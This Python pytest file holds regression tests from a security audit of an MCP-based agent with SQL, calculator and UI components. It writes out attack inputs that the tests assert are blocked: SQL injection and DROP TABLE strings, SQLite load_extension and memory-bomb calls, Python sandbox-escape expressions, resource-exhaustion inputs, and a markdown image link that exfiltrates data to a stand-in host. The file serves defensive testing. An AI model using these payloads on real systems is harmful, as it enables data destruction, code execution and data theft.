"""Regression tests for the security audit (see ai_prompt_log.md).

Each test pins a concrete attack from the audit so the fix cannot silently regress.
Resource-exhaustion tests run in a subprocess with a hard timeout, because a
GIL-holding big-int operation would freeze the test runner itself.
"""

from __future__ import annotations

import json
import subprocess
import sys
from pathlib import Path

import pytest

from src.client.agent_loop import (
    HARD_MAX_TURNS,
    MAX_TOOL_CALLS_PER_TURN,
    MCPAgent,
    mcp_tool_to_openai,
    openai_safe_name,
    trim_history,
    validate_max_turns,
)
from src.server.tools import sql_tool
from src.server.tools.calculator_tool import CalculationError, evaluate_expression
from src.server.tools.sql_tool import UnsafeQueryError, validate_read_only_sql
from tests.test_agent_loop import FakeOpenAI, _response, _tool_call

ROOT = Path(__file__).resolve().parents[1]


# --------------------------------------------------------------------------- #
# A. SQL injection & read-only bypass
# --------------------------------------------------------------------------- #
@pytest.mark.parametrize(
    "sql",
    [
        "DROP/**/TABLE inventory",                       # inline-comment keyword split
        "SELECT 1;/**/DROP TABLE inventory",             # stacked + comment
        "SELECT * FROM orders; DROP TABLE inventory;--",  # the workbench probe
        "sElEcT 1;\n\tdRoP\tTABLE inventory",            # case / whitespace games
        "WITH x AS (SELECT 1) REPLACE INTO orders SELECT * FROM orders",
        "WITH x AS (SELECT 1) INSERT OR REPLACE INTO orders SELECT * FROM orders",
        "SELECT 1 " + "/*" * 40_000,                     # oversized / unterminated comment flood
    ],
)
def test_sql_bypass_attempts_rejected(sql: str) -> None:
    with pytest.raises(UnsafeQueryError):
        validate_read_only_sql(sql)


@pytest.mark.parametrize(
    "sql",
    [
        "SELECT load_extension('evil.dll')",
        "SELECT length(zeroblob(900000000))",
        "SELECT length(hex(randomblob(400000000)))",
        "SELECT * FROM pragma_query_only",  # non-introspection pragma via table-valued function
    ],
)
async def test_dangerous_sqlite_functions_denied_by_authorizer(sql: str) -> None:
    out = await sql_tool.query_database(sql)
    assert out.startswith("ERROR [query_database] SQLiteError") and "authorizer" in out


async def test_value_length_limit_stops_memory_bombs() -> None:
    out = await sql_tool.query_database("SELECT length(hex(printf('%.*c', 900000, 'x')))")
    assert "byte limit" in out


def _sqlite_requests_write_auth_for_pragma_functions() -> bool:
    """Older SQLite (e.g. 3.40 in Debian bookworm) asks the authorizer for SQLITE_UPDATE on
    sqlite_master while resolving pragma_table_info(); newer versions (e.g. 3.53) do not."""
    import sqlite3

    conn = sqlite3.connect(f"{sql_tool.get_db_path().as_uri()}?mode=ro", uri=True)
    seen: list[int] = []
    conn.set_authorizer(lambda action, *_: (seen.append(action), sqlite3.SQLITE_OK)[1])
    try:
        conn.execute("SELECT name FROM pragma_table_info('orders')").fetchall()
    finally:
        conn.close()
    return sqlite3.SQLITE_UPDATE in seen


async def test_false_positives_fixed() -> None:
    assert "| n |" in await sql_tool.query_database("SELECT replace(sku, 'SKU-', '') AS n FROM products LIMIT 1")
    out = await sql_tool.query_database("SELECT name FROM pragma_table_info('orders')")
    if _sqlite_requests_write_auth_for_pragma_functions():
        # Fail closed: the authorizer never grants UPDATE, even on a SQLite that asks for it spuriously.
        assert "authorizer" in out
    else:
        assert "| name |" in out


def test_connection_uses_mode_ro_and_limits() -> None:
    import sqlite3

    conn = sql_tool._connect_read_only(sql_tool.get_db_path())
    try:
        assert conn.execute("PRAGMA query_only").fetchone()[0] == 1
        assert conn.getlimit(sqlite3.SQLITE_LIMIT_LENGTH) == sql_tool.MAX_VALUE_BYTES
        assert conn.getlimit(sqlite3.SQLITE_LIMIT_ATTACHED) == 0
        with pytest.raises(sqlite3.OperationalError, match="readonly|read-only|query_only"):
            conn.execute("PRAGMA query_only = OFF")  # noqa: ERA001 - still read-only via mode=ro
            conn.execute("CREATE TABLE pwned(x)")
    finally:
        conn.close()


# --------------------------------------------------------------------------- #
# B. Math evaluator: code execution & resource exhaustion
# --------------------------------------------------------------------------- #
@pytest.mark.parametrize(
    "expr",
    [
        "__import__('os').system('ls')",
        "__import__('os').listdir('.')",
        "().__class__.__bases__[0].__subclasses__()",
        "(lambda: 1)()",
        "eval('1')",
        "exec('1')",
        "[x for x in (1, 2)]",
        "1e308 * 10",  # non-finite result
    ],
)
def test_code_execution_and_bad_results_rejected(expr: str) -> None:
    with pytest.raises(CalculationError):
        evaluate_expression(expr)


@pytest.mark.parametrize(
    "expr",
    ["(10**4000)**10000", "round(1, -1000000000)", "factorial(1000)**10", "-" * 499 + "1"],
)
def test_resource_exhaustion_rejected_quickly(expr: str) -> None:
    code = (
        "import sys; sys.path.insert(0, '.');"
        "from src.server.tools.calculator_tool import calculate_expression as c;"
        f"print(c({expr!r}))"
    )
    proc = subprocess.run([sys.executable, "-c", code], cwd=ROOT, capture_output=True, text=True, timeout=10)
    assert proc.stdout.startswith("ERROR [calculate_expression]"), proc.stdout + proc.stderr


# --------------------------------------------------------------------------- #
# C. MCP -> OpenAI schema translation
# --------------------------------------------------------------------------- #
def test_schema_translation_shape_and_no_mutation() -> None:
    from mcp.types import Tool

    schema = {"type": "object", "title": "X", "properties": {"q": {"type": "string"}}, "required": ["q"]}
    tool = Tool(name="db.query/v2", description="Run it", input_schema=schema)
    out = mcp_tool_to_openai(tool)
    assert out["type"] == "function"
    assert set(out["function"]) == {"name", "description", "parameters"}
    assert out["function"]["name"] == "db_query_v2"
    assert out["function"]["parameters"] == {"type": "object", "properties": {"q": {"type": "string"}},
                                             "required": ["q"]}
    out["function"]["parameters"]["properties"]["q"]["type"] = "integer"
    assert tool.input_schema["properties"]["q"]["type"] == "string"  # deep copy: cache untouched
    assert "title" in tool.input_schema


def test_safe_name_collisions_and_length() -> None:
    taken = {"a_b"}
    assert openai_safe_name("a.b", taken) == "a_b_2"
    assert len(openai_safe_name("x" * 200)) == 64


# --------------------------------------------------------------------------- #
# D. Loop bounds, error containment, state growth
# --------------------------------------------------------------------------- #
@pytest.mark.parametrize("bad", [0, -1, HARD_MAX_TURNS + 1, True, 2.5])
def test_max_turns_validation(bad) -> None:
    with pytest.raises(ValueError):
        validate_max_turns(bad)


async def test_llm_call_count_is_hard_bounded() -> None:
    looping = [_response(tool_calls=[_tool_call(f"c{i}", "calculate_expression", {"expression": f"{i}+1"})])
               for i in range(3)]
    fake = FakeOpenAI([*looping, _response(content="final")])
    async with MCPAgent(openai_client=fake) as agent:
        result = await agent.run("loop", max_turns=3)
    assert result.hit_max_turns and len(fake.requests) == 3 + 1


async def test_fan_out_cap_answers_every_tool_call_id() -> None:
    n = MAX_TOOL_CALLS_PER_TURN + 3
    calls = [_tool_call(f"c{i}", "calculate_expression", {"expression": f"{i}*2"}) for i in range(n)]
    fake = FakeOpenAI([_response(tool_calls=calls), _response(content="ok")])
    async with MCPAgent(openai_client=fake) as agent:
        result = await agent.run("burst")
    skipped = [c for c in result.tool_calls if "SkippedToolCall" in c.result]
    assert len(skipped) == 3
    tool_ids = [m["tool_call_id"] for m in fake.requests[-1]["messages"] if m["role"] == "tool"]
    assert tool_ids == [f"c{i}" for i in range(n)]


async def test_identical_failed_call_not_re_executed() -> None:
    bad = {"sql_query": "DROP TABLE orders"}
    fake = FakeOpenAI([
        _response(tool_calls=[_tool_call("a", "query_database", bad)]),
        _response(tool_calls=[_tool_call("b", "query_database", bad)]),
        _response(content="gave up"),
    ])
    async with MCPAgent(openai_client=fake) as agent:
        result = await agent.run("try twice")
    assert "RejectedQuery" in result.tool_calls[0].result
    assert "RepeatedFailedCall" in result.tool_calls[1].result


async def test_history_rolled_back_when_llm_fails_mid_run() -> None:
    class Boom(FakeOpenAI):
        async def _create(self, **kwargs):  # first call returns tool_calls, second raises
            if self.requests:
                raise RuntimeError("API down")
            return await super()._create(**kwargs)

    fake = Boom([_response(tool_calls=[_tool_call("a", "calculate_expression", {"expression": "1+1"})])])
    history: list[dict] = [{"role": "user", "content": "earlier"}, {"role": "assistant", "content": "ok"}]
    async with MCPAgent(openai_client=fake) as agent:
        with pytest.raises(RuntimeError, match="API down"):
            await agent.run("new question", history)
    assert history == [{"role": "user", "content": "earlier"}, {"role": "assistant", "content": "ok"}]


def test_trim_history_keeps_tool_pairs_intact() -> None:
    exchange = [
        {"role": "user", "content": "q" * 400},
        {"role": "assistant", "content": None, "tool_calls": [{"id": "t", "type": "function",
                                                              "function": {"name": "x", "arguments": "{}"}}]},
        {"role": "tool", "tool_call_id": "t", "content": "r" * 400},
        {"role": "assistant", "content": "a"},
    ]
    history = [dict(m) for m in exchange * 5]
    trim_history(history, max_chars=2_000)
    assert history[0]["role"] == "user"
    assert len(history) % 4 == 0 and 0 < len(history) < 20
    ids = {tc["id"] for m in history for tc in m.get("tool_calls", [])}
    assert all(m["tool_call_id"] in ids for m in history if m["role"] == "tool")


async def test_tool_exceptions_become_tool_messages_not_crashes() -> None:
    fake = FakeOpenAI([
        _response(tool_calls=[
            _tool_call("a", "query_database", {"sql_query": 123}),          # schema validation error
            _tool_call("b", "calculate_expression", "{not json"),           # malformed JSON
            _tool_call("c", "no_such_tool", {}),                            # hallucinated tool
        ]),
        _response(content="recovered"),
    ])
    async with MCPAgent(openai_client=fake) as agent:
        result = await agent.run("break things")
        assert result.answer == "recovered"
        assert all(c.is_error and c.result.startswith("ERROR") for c in result.tool_calls)
        assert (await agent.execute_tool_call("calculate_expression", json.dumps({"expression": "2*3"}))).result \
            == "2*3 = 6"  # server still healthy


# --------------------------------------------------------------------------- #
# E. UI hardening
# --------------------------------------------------------------------------- #
def test_markdown_image_exfiltration_neutralised() -> None:
    from src.ui.sanitize import safe_markdown

    out = safe_markdown("Total is 5 ![pixel](https://evil.example/?d=secret) and ![r][ref] done")
    assert "evil.example" not in out
    assert "[image removed: pixel]" in out and "[image removed: r]" in out
    assert safe_markdown("[a normal link](https://example.com)") == "[a normal link](https://example.com)"


def test_streamlit_bound_to_localhost() -> None:
    assert 'address = "localhost"' in (ROOT / ".streamlit" / "config.toml").read_text(encoding="utf-8")
